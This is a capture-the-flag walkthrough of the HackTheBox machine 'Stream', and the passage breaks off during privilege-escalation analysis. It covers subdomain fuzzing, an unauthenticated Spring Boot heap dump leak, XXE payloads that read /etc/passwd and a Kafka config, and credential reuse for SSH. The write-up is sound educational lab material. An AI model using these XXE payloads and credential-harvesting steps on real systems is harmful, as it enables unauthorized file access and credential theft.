---
layout: writeup-layout.njk
title: "HTB Season 12: Stream — Full Walkthrough"
icon: "/img/stream/stream.webp"
date: 2026-12-04
category: BOOT2ROOT
tags: ["writeups", "htb", "boot2root", "linux", "xxe", "clickhouse", "kafka", "spring-boot"]
tldr: "A black-box Linux box where a leaked Spring Boot heap dump, an XXE bug in an airline data-ingest pipeline, and a sloppy root-owned cleanup script chain together into full root."
description: "Full walkthrough of HTB's Stream: vhost enumeration → Actuator heap dump leak → XXE file read → Kafka/ClickHouse credential reuse → /proc credential sniffing → ClickHouse file()-write to root."
---

| Field | Detail |
|---|---|
| **Author** | r3yshellz |
| **Platform / Difficulty** | HackTheBox Machine — Medium (845 XP) — Linux |
| **Machine Author** | 7u9y |
| **Core Techniques** | Vhost Enumeration · Spring Boot Actuator Heap Dump Leak · XXE Injection · Kafka/ClickHouse Credential Reuse · `/proc` Credential Sniffing (CWE-214) · ClickHouse `file()` Write Primitive → Root |

### Attack Chain Overview

```mermaid
graph LR
    A[Nmap: 22 / 80 / 8081 / 44973] --> B[Vhost & Content Discovery<br/>api. / db. subdomains]
    B --> C[Actuator /heapdump leak<br/>svc_events creds]
    C --> D[ClickHouse HTTP access<br/>as svc_events]
    D --> E[XXE in AIDX ingest<br/>read /etc/passwd + Kafka config]
    E --> F[Kafka SASL creds<br/>svc-infra]
    F --> G[SSH foothold<br/>as svc-infra]
    G --> H["/proc sniff: DLQ drainer leaks<br/>ClickHouse default password"]
    H --> I[ClickHouse file-write<br/>overwrites root-run formatter]
    I --> J[SUID /bin/bash<br/>via root timer]
    J --> K[Root shell]
```

### <svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 6h16M4 12h12M4 18h16"/></svg> Simple Explanation

Picture an airport's back-office data pipeline: a public-facing API accepts flight-update messages, forwards them to a message queue, and a background "cleanup crew" quietly deals with any message that doesn't parse correctly. Stream breaks at almost every link in that chain. A debugging endpoint left wide open on the web app hands over a slice of the server's memory — and buried inside it, a database password. That password opens a side door into the message pipeline, which turns out to happily follow instructions hidden inside what should be plain data, letting us read files straight off the server. One of those files hands us SSH access. Once inside, we notice the "cleanup crew" runs as root and blindly trusts a file we're allowed to overwrite — we just need its database password, which we catch by watching the process list for a split second while it flashes by in plain text. From there, it's a short hop to a root shell.

---

## 1. Challenge Description

**Machine Information**

This is a fully black-box HackTheBox Boot2Root machine. No scenario text, story, or challenge files are handed out beyond the machine card itself (name, OS, difficulty, and point value listed in the header table above) — the only starting point is the target IP.

**Initial access info:**

| Component | Detail |
|---|---|
| Target | `10.129.247.123` (Stream, HTB) |
| Initial Information | None — no credentials or files are provided up front |
| Note | No challenge files or starting credentials were given, just the target IP. This is standard for an HTB boot2root box and mirrors a real-world black-box pentest. |

## 2. Concepts You Need to Understand

- **Virtual Hosting / Subdomain Enumeration:** One web server can quietly host several different "sites," each tied to a different hostname (e.g. `api.example.com` vs `db.example.com`). If you only ever visit it by IP, you miss everything that isn't the default site — you have to guess hostnames to find the rest.
- **Spring Boot Actuator & Heap Dump:** Actuator is a set of built-in monitoring endpoints for Spring Boot applications. `/actuator/heapdump` dumps a snapshot of the entire JVM memory at that instant — including, often, database credentials, session tokens, and other secrets the application was holding in memory.
- **XML External Entity (XXE) Injection:** Happens when an XML parser is configured to resolve external entities (`<!ENTITY xxe SYSTEM "file:///etc/passwd">`). A message that looks like ordinary data can instruct the parser to read arbitrary files from disk and echo their contents back.
- **Dead Letter Queue (DLQ):** A common messaging pattern where any message that fails processing (e.g. malformed XML) gets routed to a separate "reject" topic instead of being dropped, so it can be inspected or retried later — often by a separate, privileged "cleanup" process.
- **`/proc/<PID>/cmdline` Exposure (CWE-214):** On Linux, the full command line — including any arguments — used to start a process is visible to any local user via `/proc/<PID>/cmdline`, for as long as that process is running. Passing a secret as a `--password` CLI flag means it's briefly readable by anyone on the box.
- **ClickHouse `file()` Table Function:** ClickHouse can read and write files on disk relative to its configured `user_files` directory using the `file()` function — a legitimate feature that becomes dangerous if that directory also happens to be a path some other privileged process trusts and executes.
- **SUID Binaries:** A SUID bit on an executable makes it run with the file owner's privileges rather than the caller's. `chmod u+s /bin/bash` turns `bash -p` into an instant root shell for anyone who can run it.

## 3. Reconstructing the Thought Process (Recon & Analysis)

**What I saw first:** A single IP with no other hints — a completely black-box Linux target.

**Initial hypothesis:** Start with a full TCP port scan to map the attack surface, then dig into whatever web services turn up, since HTTP almost always hides the largest surface area on a box like this.

**Why this hypothesis made sense:** With zero information given up front, broad reconnaissance has to come before any targeted testing — there's nothing to target yet.

#### Step 1 — Reconnaissance

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Map out the network layout of the target.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
$ sudo nmap -sS -Pn -p- -T4 <TARGET-IP>
```
- Fast full-port sweep across all 65535 TCP ports.

```bash
$ sudo nmap -A -T4 -p 22,80,8081,44973 <TARGET-IP>
```
- Service/version and script scan against only the ports found open above.

> Adding the discovered hostname to `/etc/hosts`
```bash
$ echo '<TARGET-IP> api.htb-airport.htb htb-airport.htb' | sudo tee -a /etc/hosts
10.129.247.123 api.htb-airport.htb

$ ping -c 4 api.htb-airport.htb
PING api.htb-airport.htb (10.129.247.123) 56(84) bytes of data.
64 bytes from api.htb-airport.htb (10.129.247.123): icmp_seq=1 ttl=63 time=233 ms
64 bytes from api.htb-airport.htb (10.129.247.123): icmp_seq=2 ttl=63 time=232 ms
64 bytes from api.htb-airport.htb (10.129.247.123): icmp_seq=3 ttl=63 time=232 ms
64 bytes from api.htb-airport.htb (10.129.247.123): icmp_seq=4 ttl=63 time=232 ms

--- api.htb-airport.htb ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3003ms
rtt min/avg/max/mdev = 232.219/232.503/233.001/0.302 ms
```
- Makes the vhost reachable from our box.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-04 06:53 +0000
Nmap scan report for 10.129.247.123 (10.129.247.123)
Host is up (0.23s latency).
Not shown: 65531 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
8081/tcp  open  blackice-icecap
44973/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 273.01 seconds
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-04 07:02 +0000
Nmap scan report for 10.129.247.123 (10.129.247.123)
Host is up (0.23s latency).

PORT      STATE SERVICE    VERSION
22/tcp    open  ssh        OpenSSH 9.6p1 Ubuntu 3ubuntu13.19 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp    open  http       nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://api.htb-airport.htb/
8081/tcp  open  http       Uvicorn
|_http-server-header: uvicorn
|_http-title: Site doesn't have a title (application/json).
44973/tcp open  tcpwrapped
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Network Distance: 2 hops

Nmap done: 1 IP address (1 host up) scanned in 21.61 seconds
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

Four ports are open — here's the priority order for the next step:

- **Port 22 — SSH (OpenSSH 9.6p1 Ubuntu):** Modern OpenSSH version, so an SSH-specific exploit is unlikely; the version string does help fingerprint the OS (points to Ubuntu 24.04) and confirms this is a credential-reuse target, not a vulnerable-daemon target. *(MITRE ATT&CK T1021.004 — Remote Services: SSH)*
- **Port 80 — HTTP (nginx 1.24.0):** The key signal is `"Did not follow redirect to http://api.htb-airport.htb/"` — nginx is doing name-based virtual hosting and redirecting the bare IP to a vhost we don't yet have in `/etc/hosts`. That strongly implies there are more subdomains to find. *(OWASP WSTG-INFO-05 — Subdomain Enumeration; MITRE ATT&CK T1590.002)*
- **Port 8081 — HTTP (Uvicorn):** `application/json` with no title is the classic signature of a Python ASGI service (FastAPI/Uvicorn) exposed directly to the internet rather than sitting behind nginx — a likely place to find an OpenAPI spec and raw API endpoints. *(OWASP API Security Top 10; MITRE ATT&CK T1190 — Exploit Public-Facing Application)*
- **Port 44973 — tcpwrapped:** Accepts the TCP handshake but closes on every protocol probe Nmap tries. Could be a custom internal service, a firewall doing stateful inspection, or simply a dead end. Low priority — noted and parked rather than chased immediately. *(PTES — Information Gathering: Network Enumeration)*

> 💡 **Insight:** An nginx redirect to a hostname you haven't added to `/etc/hosts` yet is one of the most reliable "there's more here" signals in a black-box web assessment.

#### Step 2 — Virtual Host Discovery & Web Enumeration

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find the vhosts nginx is serving and map out what's running behind them.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

```bash
$ curl -s http://api.htb-airport.htb
$ curl -s http://api.htb-airport.htb:8081
```
- Checked the response on the new vhost — no HTML UI at all, just raw JSON.

```bash
$ curl -s -o /dev/null -w '%{size_download}\n' \
  -H 'Host: acak-tidak-ada.htb-airport.htb' http://htb-airport.htb/
178
```
- Calibrated a baseline response size for a non-existent vhost, to filter noise out of `ffuf`.

```bash
$ ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u http://htb-airport.htb -H "Host: FUZZ.htb-airport.htb" -fs 178 -c
```
- Fuzzed for additional subdomains using the baseline size as a filter.

```bash
$ curl -s http://$TARGET:8081/openapi.json | python3 -m json.tool
$ curl -s http://$TARGET:8081/health
$ curl -s -i http://$TARGET:8081/feeds/aidx
$ curl -s -i 'http://db.htb-airport.htb/?query=SELECT%201'
$ curl -s http://api.htb-airport.htb/status
```
- Mapped out the application surface using everything discovered so far.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
{"service":"terminal-edge-gateway","status":"operational","version":"1.0.0","node":"tg-edge-01","region":"eu-central-1","uptime":"0d 1h 10m 20s","upstreams":{"flight-data-service":"UP","boarding-control":"UP","gate-assignment":"UP","passenger-manifest":"UP"},"message":"All terminal gateway systems are operational.","timestamp":"2026-12-04T07:38:16.590370125Z"}
```
- `api.htb-airport.htb/status` is a **gateway** fronting four named upstreams — worth fuzzing for proxied paths later.

```text
{"service":"AIDX flight-leg ingest","what":"Accepts AIDX XML for processing","how":{"method":"POST","path":"/feeds/aidx","content_type":"application/xml","max_bytes":262144},"required_elements":["IATA_AIDX_FlightLegNotifRQ","Originator","FlightLeg","LegIdentifier"],"note":"Ingest does not parse. Full validation happens downstream.","health":"GET /health"}
```
- Port 8081 is an **AIDX flight-leg ingest** service. The note *"Ingest does not parse. Full validation happens downstream"* is the standout detail — a classic **parser-differential** setup. If the service accepting the message doesn't validate it, but something downstream does, that downstream parser is a candidate for XXE, entity-expansion DoS, or validation bypass.

```text
        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://htb-airport.htb
 :: Wordlist         : FUZZ: subdomains-top1million-5000.txt
 :: Header           : Host: FUZZ.htb-airport.htb
 :: Filter           : Response size: 178
________________________________________________

api                     [Status: 200, Size: 362, Words: 9, Lines: 1, Duration: 240ms]
db                      [Status: 200, Size: 4, Words: 1, Lines: 2, Duration: 237ms]
:: Progress: [4989/4989] :: Job [1/1] :: 171 req/sec :: Duration: [0:00:30] :: Errors: 0 ::
```
- A second subdomain, **`db`**, turns up.

```bash
$ echo '<TARGET-IP> db.htb-airport.htb' | sudo tee -a /etc/hosts
```
- Added the new vhost to `/etc/hosts` as well.

```text
HTTP/1.1 401 Unauthorized
Server: nginx/1.24.0 (Ubuntu)
X-ClickHouse-Server-Display-Name: stream
X-ClickHouse-Exception-Code: 194
WWW-Authenticate: Basic realm="ClickHouse server HTTP API"

Code: 194. DB::Exception: default: Authentication failed: password is incorrect, or there is no user with such name
...
The password for default user is typically located at /etc/clickhouse-server/users.d/default-password.xml
```
- `db.htb-airport.htb` is a **ClickHouse HTTP interface** guarded by Basic Auth — the error even helpfully names the config path where the password normally lives.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

Port 8081 runs a FastAPI/Uvicorn ingest service that accepts AIDX flight-update XML at `/feeds/aidx` (capped at 256 KB), pushes it onto a `aidx.flightleg.raw.v1` topic, and explicitly admits that *validation happens downstream* — a strong hint at an XXE or parser-differential bug further down the pipeline. Meanwhile, `db.htb-airport.htb` fronts a ClickHouse server (`X-ClickHouse-Server-Display-Name: stream`) behind HTTP Basic Auth, for which we don't yet have valid credentials.

#### Step 3 — Content Discovery

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find any admin/debug endpoints leaking on the Spring Boot `api` vhost.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
$ ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt \
  -u http://api.htb-airport.htb/FUZZ -mc all -fc 404 -c
```
- Directory/content discovery on the `api` vhost.

```bash
$ curl -si http://api.htb-airport.htb/actuator
```
- Checked the contents of the newly found endpoint.

> Downloading the heap dump and grepping it for secrets
```bash
$ mkdir -p loot
$ curl -sS -D loot/heapdump.headers -o loot/heapdump.bin \
  http://api.htb-airport.htb/actuator/heapdump
$ file loot/heapdump.bin
$ strings -n 8 loot/heapdump.bin > loot/heap-strings.txt
$ grep -nE -C3 'setJdbcUrl|setUsername|setPassword|jdbc:|svc_' loot/heap-strings.txt
```
- Downloaded the heap dump, extracted printable strings, and filtered for anything credential-shaped.

```bash
$ curl -sS --user 'svc_events:<redacted>' \
  --data-binary 'SELECT currentUser(), version()' http://db.htb-airport.htb/
$ CH() { curl -sS --user 'svc_events:<redacted>' --data-binary "$1" http://db.htb-airport.htb/; }

CH 'SHOW DATABASES'
CH 'SHOW TABLES FROM partner_feed'
CH 'SHOW GRANTS'
CH 'SHOW CREATE TABLE partner_feed.flightleg_raw_kafka'
CH 'SHOW CREATE TABLE partner_feed.flightleg_json_kafka'
```
- Validated the leaked credential against the ClickHouse endpoint that previously returned `401 Unauthorized`.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
 :: Wordlist         : FUZZ: raft-medium-words.txt
 :: Filter           : Response status: 404
________________________________________________

error                   [Status: 500, Size: 68, Words: 1, Lines: 1, Duration: 251ms]
status                  [Status: 200, Size: 362, Words: 9, Lines: 1, Duration: 236ms]
health                  [Status: 200, Size: 15, Words: 1, Lines: 1, Duration: 320ms]
actuator                [Status: 200, Size: 169, Words: 1, Lines: 1, Duration: 234ms]
:: Progress: [63088/63088] :: Job [1/1] :: 169 req/sec :: Duration: [0:07:07] :: Errors: 0 ::
```
- `/actuator` is a new, very promising hit.

```text
HTTP/1.1 200
Content-Type: application/vnd.spring-boot.actuator.v3+json

{"_links":{"self":{"href":"http://api.htb-airport.htb/actuator","templated":false},"heapdump":{"href":"http://api.htb-airport.htb/actuator/heapdump","templated":false}}}
```
- Confirms a **live, unauthenticated `/actuator/heapdump` endpoint**.

```text
loot/heapdump.bin: Java HPROF dump, created Fri Dec 4 08:52:53 2026
[...]
112644:svc_events
[...]
216715:setJdbcUrl
[...]
234068:svc_events!
234069:jdbc:h2:mem:terminaldb;MODE=PostgreSQL;DB_CLOSE_DELAY=-1!
234070-com.htb.terminal.config.DataSourceConfig!
[...]
260206-java/lang/Object
260207-com/zaxxer/hikari/HikariConfig
260208-(com/htb/terminal/config/DataSourceConfig
260209:8jdbc:h2:mem:terminaldb;MODE=PostgreSQL;DB_CLOSE_DELAY=-1
260210:setJdbcUrl
260212:svc_events
260213:setUsername
260214-<redacted>
260215:setPassword
260216-terminal-edge-pool
[...]
[+ a large amount of unrelated Spring/Hibernate/H2 class-metadata noise, omitted]
```
- A **135+ MB heap dump** of noisy JVM internals, but filtering for credential-shaped keywords pays off immediately: a HikariCP connection pool (`com.htb.terminal.config.DataSourceConfig`) is holding the username **`svc_events`** and an adjacent password right next to `setUsername`/`setPassword` calls.

```text
svc_events      26.8.1.1746

partner_feed
flightleg_json
flightleg_json_kafka
flightleg_json_mv
flightleg_raw
flightleg_raw_kafka
flightleg_raw_mv
GRANT SELECT, INSERT ON partner_feed.* TO svc_events
CREATE TABLE partner_feed.flightleg_raw_kafka (`raw` String) ENGINE = Kafka
  SETTINGS kafka_broker_list = 'localhost:9092', kafka_topic_list = 'aidx.flightleg.raw.v1', ...
CREATE TABLE partner_feed.flightleg_json_kafka (`raw` String) ENGINE = Kafka
  SETTINGS kafka_broker_list = 'localhost:9092', kafka_topic_list = 'aidx.flightleg.json.v1', ...
```
- The credential works. ClickHouse confirms the version, the `partner_feed` database, and — critically — that the `flightleg_raw_kafka` / `flightleg_json_kafka` tables are **Kafka engine tables** reading straight from the raw/JSON topics behind the AIDX ingest service. This means we now have a way to peek at whatever the downstream parser produces.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

`/actuator/heapdump` is a snapshot of the entire JVM heap at the moment it's requested — any object still in memory, including open database connections and the credentials that built them, is fair game. The fact that it's reachable without authentication means a Spring Boot application exposed a debugging endpoint that should never ship to production, and it cost us a working ClickHouse credential for free.

## 4. Exploitation / Solution

#### Step 4 — XXE Injection: File Read via the Downstream XML Parser

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Turn the "validation happens downstream" hint from Step 2 into an arbitrary file-read primitive.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> A benign marker, sent first to confirm the ingest → Kafka → ClickHouse pipeline is actually wired together
```bash
$ mkdir -p exploits
$ cat > exploits/aidx-marker.xml <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<IATA_AIDX_FlightLegNotifRQ Version="22.1" TransactionIdentifier="marker-001">
<Originator CompanyShortName="HTB" Code="LH"/>
<FlightLeg><LegIdentifier>
<Airline CodeContext="3">LH</Airline><FlightNumber>999</FlightNumber>
<DepartureAirport CodeContext="3">FRA</DepartureAirport>
<ArrivalAirport CodeContext="3">MUC</ArrivalAirport>
<OriginDate>2026-10-11</OriginDate>
</LegIdentifier></FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>
EOF

$ curl -sS -X POST http://10.129.247.123:8081/feeds/aidx \
  -H 'Content-Type: application/xml' --data-binary @exploits/aidx-marker.xml
sleep 3
CH "SELECT transaction_id FROM partner_feed.flightleg_raw WHERE transaction_id='marker-001'"
CH "SELECT transaction_id FROM partner_feed.flightleg_json WHERE transaction_id='marker-001'"
```
- Confirms the full ingest-to-database pipeline before risking a destructive payload.

> External entity payload: read `/etc/passwd`
```bash
$ cat > exploits/xxe-passwd.xml <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE IATA_AIDX_FlightLegNotifRQ [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<IATA_AIDX_FlightLegNotifRQ Version="22.1" TransactionIdentifier="xxe-passwd-001">
<Originator CompanyShortName="HTB" TravelSector="A" Code="LH"/>
<FlightLeg><LegIdentifier>
<Airline CodeContext="3">LH</Airline>
<FlightNumber>&xxe;</FlightNumber>
<DepartureAirport CodeContext="3">FRA</DepartureAirport>
<ArrivalAirport CodeContext="3">MUC</ArrivalAirport>
<OriginDate>2026-10-11</OriginDate>
</LegIdentifier></FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>
EOF

$ curl -sS -X POST http://10.129.247.123:8081/feeds/aidx \
  -H 'Content-Type: application/xml' --data-binary @exploits/xxe-passwd.xml

$ sleep 3
curl -sS --user 'svc_events:<redacted>' \
  --data-binary "SELECT transaction_id, event FROM partner_feed.flightleg_json WHERE transaction_id = 'xxe-passwd-001' FORMAT Vertical" \
  http://10.129.247.123/
```
- Smuggled the external entity into the `FlightNumber` field, which the downstream parser blindly places into the JSON event.

> Follow-up: read the Kafka broker configuration for stronger credentials
```bash
$ cat > exploits/xxe-kafka.xml <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE IATA_AIDX_FlightLegNotifRQ [
<!ENTITY xxe SYSTEM "file:///opt/kafka_2.13-4.3.1/config/server.properties">
]>
<IATA_AIDX_FlightLegNotifRQ Version="22.1" TransactionIdentifier="xxe-kafka-001">
<Originator CompanyShortName="HTB" TravelSector="A" Code="LH"/>
<FlightLeg><LegIdentifier>
<Airline CodeContext="3">LH</Airline>
<FlightNumber>&xxe;</FlightNumber>
<DepartureAirport CodeContext="3">FRA</DepartureAirport>
<ArrivalAirport CodeContext="3">MUC</ArrivalAirport>
<OriginDate>2026-10-12</OriginDate>
</LegIdentifier></FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>
EOF

$ curl -sS -X POST http://10.129.247.123:8081/feeds/aidx \
  -H 'Content-Type: application/xml' --data-binary @exploits/xxe-kafka.xml

$ sleep 3
curl -sS --user 'svc_events:<redacted>' \
  --data-binary "SELECT event FROM partner_feed.flightleg_json WHERE transaction_id = 'xxe-kafka-001' FORMAT Vertical" \
  http://db.htb-airport.htb/ | grep -iE 'sasl|password|user_svc'
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
{"accepted":true,"topic":"aidx.flightleg.raw.v1"}
Code: 47. DB::Exception: Unknown expression identifier `transaction_id` in scope ... (UNKNOWN_IDENTIFIER)
marker-001
```
- The raw-topic table has a different schema than expected, but the **JSON** table returns `marker-001` cleanly — proof the whole pipeline (ingest → Kafka → parser → ClickHouse) is connected end to end before we send anything dangerous.

```text
Row 1:
──────
JSONExtractS⋯ht_number'): root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[...]
svc-infra:x:1000:1000:,,,:/home/svc-infra:/bin/bash
clickhouse:x:996:987::/nonexistent:/bin/false
martin_cole:x:1001:1001:,,,:/home/martin_cole:/bin/bash
[...]
```
- `/etc/passwd` comes back inside the `FlightNumber` field — **confirmed arbitrary file read via XXE**. Two interesting local accounts stand out for later: `svc-infra` and `martin_cole`.

```text
Row 1:
──────
kafka_config: # Licensed to the Apache Software Foundation...
[...]
listeners=PLAINTEXT://127.0.0.1:9092,SASL_PLAINTEXT://127.0.0.1:9094,CONTROLLER://127.0.0.1:9093
[...]
sasl.enabled.mechanisms=PLAIN
listener.name.sasl_plaintext.plain.sasl.jaas.config=org.apache.kafka.common.security.plain.PlainLoginModule required \
  user_svc_infra="<redacted>";

authorizer.class.name=org.apache.kafka.metadata.authorizer.StandardAuthorizer
allow.everyone.if.no.acl.found=true
```
- The Kafka `server.properties` leaks a **SASL credential for `svc_infra`**, which turns out to double as that user's SSH password.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

The ingest API's own documentation told us it doesn't validate XML — the downstream `parser_worker.py` does, using `lxml` with `resolve_entities=True`. That one flag is the entire bug: any `<!ENTITY>` declaration in a submitted message gets resolved and the file contents get folded straight into the canonical JSON event that lands in ClickHouse, which we can read back with our earlier `svc_events` credential. This gave us both a confirmation read (`/etc/passwd`) and, more usefully, a second credential (`svc-infra`) straight out of the Kafka broker config.

#### Step 5 — Foothold & Post-Exploitation Enumeration

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Get a shell with the leaked credential and look for a path to privilege escalation.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

```bash
svc-infra@stream:~$ whoami
svc-infra@stream:~$ id
svc-infra@stream:~$ ls -la
svc-infra@stream:~$ pwd
svc-infra@stream:~$ ls /home
svc-infra@stream:~$ sudo -l
```
- Baseline enumeration right after logging in over SSH with the `svc-infra` credential from Step 4.

```bash
svc-infra@stream:~$ ps auxww | grep -Ei 'clickhouse|kafka|aidx' | grep -v grep
svc-infra@stream:~$ systemctl list-units --type=service --all --no-pager | grep -Ei 'aidx|kafka|clickhouse'
svc-infra@stream:~$ systemctl cat aidx-dlq-drainer.service
svc-infra@stream:~$ systemctl list-timers --all | grep -i aidx
svc-infra@stream:~$ cat /opt/aidx-pipeline/aidx.env
svc-infra@stream:~$ sed -n '1,120p' /opt/aidx-pipeline/app/aidx_common.py
svc-infra@stream:~$ sed -n '1,120p' /opt/aidx-pipeline/app/parser_worker.py
svc-infra@stream:~$ cat /opt/ops/dlq_drainer.py
```
- Mapped out the running services, then read every piece of source code reachable from `svc-infra`'s permissions.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
uid=1000(svc-infra) gid=1000(svc-infra) groups=1000(svc-infra),100(users)
/home/svc-infra
martin_cole  svc-infra
[sudo] password for svc-infra:
Sorry, user svc-infra may not run sudo on stream.
```
- A low-privilege foothold — no sudo rights, nothing obviously exploitable at the OS level yet.

```text
svc-inf+    1269  /opt/aidx-pipeline/venv/bin/uvicorn ingest_api:app --host 0.0.0.0 --port 8081
svc-inf+    1274  /opt/aidx-pipeline/venv/bin/python parser_worker.py
svc-inf+    1286  java [...] kafka.Kafka /opt/kafka_2.13-4.3.1/config/server.properties
clickho+    1314  clickhouse-watchdog --config-file=/etc/clickhouse-server/config.xml
clickho+    1914  /usr/bin/clickhouse-server --config-file=/etc/clickhouse-server/config.xml
```
- Confirms the ingest API, parser worker, Kafka, and ClickHouse all run as expected service accounts — nothing runs as root here.

```text
aidx-dlq-drainer.service   loaded inactive dead  AIDX DLQ drainer and quarantine handler
aidx-ingest.service        loaded active  running AIDX ingest API (HTTP -> Kafka raw topic)
aidx-parser.service        loaded active  running AIDX parser worker (Kafka raw -> JSON topic)
clickhouse-server.service  loaded active  running ClickHouse Server
kafka.service              loaded active  running Apache Kafka Distributed Message Broker

# /etc/systemd/system/aidx-dlq-drainer.service
[Unit]
Description=AIDX DLQ drainer and quarantine handler
After=network.target

[Service]
Type=oneshot
User=root
ExecStart=/usr/bin/python3 /opt/ops/dlq_drainer.py

-   Fri 2026-12-04 10:27:13 UTC   515ms ago   aidx-dlq-drainer.timer   aidx-dlq-drainer.service
```
- **This is the lead:** `aidx-dlq-drainer.service` runs `ExecStart=... dlq_drainer.py` as **`User=root`**, fired periodically by a systemd timer.

```python
# /opt/aidx-pipeline/app/aidx_common.py (relevant excerpt)
def _plain_parser() -> etree.XMLParser:
    return etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=False)
```
- **Root cause of Step 4's XXE, confirmed in code:** `resolve_entities=True` on the downstream `lxml` parser.

```python
# /opt/ops/dlq_drainer.py (relevant excerpt)
FORMATTER = os.environ.get("AIDX_FORMATTER",
                           "/var/lib/clickhouse/user_files/aidx_quarantine.py")
CH_PW_FILE = os.environ.get("CH_PW_FILE", "/etc/partner-sync/ch.pw")

def _pw():
    try:
        with open(CH_PW_FILE) as fh: return fh.read().strip()
    except OSError: return ""

def _record(reason, byte_len, root_tag, preview, qfile):
    ...
    subprocess.run(["clickhouse-client", "--user", "default",
                    "--password", _pw(), "-q", q], check=False)

def _format(raw):
    p = subprocess.run(["python3", FORMATTER], input=raw,
                       capture_output=True, check=False)
    ...
```
- Two problems jump out immediately:
  1. `_record()` passes the ClickHouse **`default`** user's password as a `--password` CLI argument — visible to any local user via `/proc/<PID>/cmdline` for as long as the process runs.
